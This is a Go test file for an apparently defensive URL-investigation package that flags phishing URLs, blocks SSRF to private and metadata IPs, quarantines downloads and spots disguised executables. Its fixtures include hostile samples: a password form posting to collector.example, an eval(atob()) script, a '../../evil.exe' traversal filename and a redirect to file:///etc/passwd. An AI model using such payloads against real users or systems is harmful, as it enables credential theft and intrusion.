package netinvest

import (
	"context"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func sev(r *Result, sub string) string {
	for _, f := range r.Findings {
		if strings.Contains(f.Message, sub) {
			return f.Severity
		}
	}
	return ""
}

func TestCheckURLLexical(t *testing.T) {
	cases := map[string]string{
		"http://paypal.com@evil.example/login":  "credentials/userinfo",
		"http://2130706433/a":                   "obfuscated numeric IP",
		"https://xn--pple-43d.com/":             "punycode",
		"https://bit.ly/abc":                    "shortener",
		"https://files.example/invoice.pdf.exe": "double extension",
		"hxxps://evil[.]example/payload.exe":    "executable file type",
		"https://192.168.1.5:8443/x":            "IP address",
		"javascript:alert(1)//http://x":         "",
	}
	for in, want := range cases {
		info, err := CheckURL(in)
		if want == "" { // not even a valid http host
			if err == nil && info.Scheme != "javascript" {
				t.Fatalf("%s should be rejected or flagged", in)
			}
			continue
		}
		if err != nil {
			t.Fatalf("%s: %v", in, err)
		}
		var found bool
		for _, f := range info.Findings {
			found = found || strings.Contains(f.Message, want)
		}
		if !found {
			t.Fatalf("%s: missing %q in %+v", in, want, info.Findings)
		}
	}
	info, _ := CheckURL("hxxps://evil[.]example/x")
	if info.Refanged != "https://evil.example/x" || info.Defanged != "hxxps://evil[.]example/x" {
		t.Fatalf("%+v", info)
	}
}

func TestBlockedIP(t *testing.T) {
	for _, s := range []string{"127.0.0.1", "10.1.2.3", "172.16.0.1", "192.168.0.1", "169.254.169.254", "::1", "fc00::1", "fe80::1", "100.64.0.1", "0.0.0.0", "::ffff:127.0.0.1", "224.0.0.1"} {
		if !BlockedIP(net.ParseIP(s)) {
			t.Fatalf("%s must be blocked", s)
		}
	}
	for _, s := range []string{"8.8.8.8", "1.1.1.1", "93.184.216.34", "2606:4700:4700::1111"} {
		if BlockedIP(net.ParseIP(s)) {
			t.Fatalf("%s must be allowed", s)
		}
	}
}

func TestSSRFBlockedByDefault(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { w.Write([]byte("secret")) }))
	defer srv.Close()
	_, err := Fetch(context.Background(), srv.URL, Options{QuarantineDir: t.TempDir()})
	if err == nil || !strings.Contains(err.Error(), "SSRF") {
		t.Fatalf("loopback must be blocked, got %v", err)
	}
}

func TestFetchBinaryDisguisedAndRedirect(t *testing.T) {
	mux := http.NewServeMux()
	mux.HandleFunc("/start", func(w http.ResponseWriter, r *http.Request) { http.Redirect(w, r, "/files/report.pdf", 302) })
	mux.HandleFunc("/files/report.pdf", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/pdf")
		w.Header().Set("Content-Disposition", `attachment; filename="../../evil.exe"`)
		w.Write(append([]byte("\x7fELF\x02\x01"), make([]byte, 200)...))
	})
	srv := httptest.NewServer(mux)
	defer srv.Close()
	q := filepath.Join(t.TempDir(), "q")
	res, err := Fetch(context.Background(), srv.URL+"/start", Options{QuarantineDir: q, AllowPrivate: true})
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Chain) != 2 || res.Chain[0].Status != 302 {
		t.Fatalf("chain %+v", res.Chain)
	}
	if sev(res, "bytes are an executable") != "high" || sev(res, "URL ends in .pdf") != "high" {
		t.Fatalf("disguise not detected: %+v", res.Findings)
	}
	if res.Disposition != "evil.exe" {
		t.Fatalf("filename must be reduced to base name: %q", res.Disposition)
	}
	st, err := os.Stat(res.File)
	if err != nil || st.Mode().Perm() != 0o400 || filepath.Dir(res.File) != q {
		t.Fatalf("quarantine file: %v %v", st, err)
	}
	if res.Report == nil || res.Report.Type.Kind != "executable" || res.SHA256 != res.Report.Hashes.SHA256 {
		t.Fatalf("analysis: %+v", res.Report)
	}
}

func TestFetchHTMLPhishingAndTruncate(t *testing.T) {
	page := `<html><head><title> Sign   in </title><meta http-equiv="refresh" content="0;url=http://x"></head><body>
<form action="https://collector.example/post"><input type="password" name="p"></form>
<iframe src="http://z.example" width="0" height="0"></iframe>
<script>eval(atob("` + strings.Repeat("QUJD", 200) + `"))</script></body></html>`
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/html")
		w.Write([]byte(page))
	}))
	defer srv.Close()
	res, err := Fetch(context.Background(), srv.URL, Options{QuarantineDir: t.TempDir(), AllowPrivate: true})
	if err != nil {
		t.Fatal(err)
	}
	if res.HTML == nil || res.HTML.Title != "Sign in" || res.HTML.PasswordForms != 1 || res.HTML.Iframes != 1 {
		t.Fatalf("html: %+v", res.HTML)
	}
	for _, want := range []string{"asks for a password", "meta refresh", "hidden iframe", "obfuscation", "form posts to another host"} {
		if sev(res, want) == "" {
			t.Fatalf("missing %q: %+v", want, res.Findings)
		}
	}
	if sev(res, "asks for a password") != "high" {
		t.Fatal("password form posting off-site must be high")
	}
	// truncation: hash must match the kept bytes
	res, err = Fetch(context.Background(), srv.URL, Options{QuarantineDir: t.TempDir(), AllowPrivate: true, MaxBytes: 50})
	if err != nil || !res.Truncated || res.Size != 50 {
		t.Fatalf("truncate: %+v %v", res, err)
	}
	b, _ := os.ReadFile(res.File)
	if len(b) != 50 || res.SHA256 != res.Report.Hashes.SHA256 {
		t.Fatal("hash does not describe truncated file")
	}
}

func TestRedirectToBadSchemeAndLoop(t *testing.T) {
	var srv *httptest.Server
	srv = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/s":
			http.Redirect(w, r, "file:///etc/passwd", 302)
		default:
			http.Redirect(w, r, srv.URL+"/loop", 302)
		}
	}))
	defer srv.Close()
	if _, err := Fetch(context.Background(), srv.URL+"/s", Options{QuarantineDir: t.TempDir(), AllowPrivate: true}); err == nil || !strings.Contains(err.Error(), "unsupported scheme") {
		t.Fatalf("scheme redirect: %v", err)
	}
	if _, err := Fetch(context.Background(), srv.URL+"/loop", Options{QuarantineDir: t.TempDir(), AllowPrivate: true, MaxRedirects: 3}); err == nil || !strings.Contains(err.Error(), "too many redirects") {
		t.Fatalf("loop: %v", err)
	}
}

func TestTLSSelfSignedRecorded(t *testing.T) {
	srv := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { w.Write([]byte("hi")) }))
	defer srv.Close()
	if _, err := Fetch(context.Background(), srv.URL, Options{QuarantineDir: t.TempDir(), AllowPrivate: true}); err == nil || !strings.Contains(err.Error(), "-insecure") {
		t.Fatalf("bad cert must be refused with a hint: %v", err)
	}
	res, err := Fetch(context.Background(), srv.URL, Options{QuarantineDir: t.TempDir(), AllowPrivate: true, Insecure: true})
	if err != nil || res.TLS == nil || res.TLS.Version == "" {
		t.Fatalf("tls: %+v %v", res, err)
	}
}
